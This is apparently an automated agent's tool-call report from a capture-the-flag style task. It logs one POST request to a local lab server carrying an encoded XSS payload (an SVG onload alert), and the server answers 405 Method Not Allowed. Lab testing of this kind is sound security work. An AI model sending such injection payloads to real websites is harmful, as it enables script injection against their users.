# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: check_flag_endpoints_batch
- **Call ID**: 3Io4cT9qQ9X3WLTKpkptzvM3eNC

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: name=%22%3E%3Csvg%2Fonload%3Dalert(%27%5Cx58%5Cx53%5Cx53%27)%3E
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32823/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32823/page)
[info] request packet (333 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32823
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 89
Content-Type: application/x-www-form-urlencoded

name=%2522%253E%253Csvg%252Fonload%253Dalert%28%2527%255Cx58%255Cx53%255Cx53%2527%29%253E
[info] remote 127.0.0.1:32823 is open
[info] dns: 293ns, connect: 1.344179ms, server: 2.152976ms, total: 4.837649ms
[info] response: HTTP/1.0 405 METHOD NOT ALLOWED (body size: 178)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-2241979281.txt
[info] response packet (376 bytes):
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:41:06 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>

``````````

## STDERR

(empty)
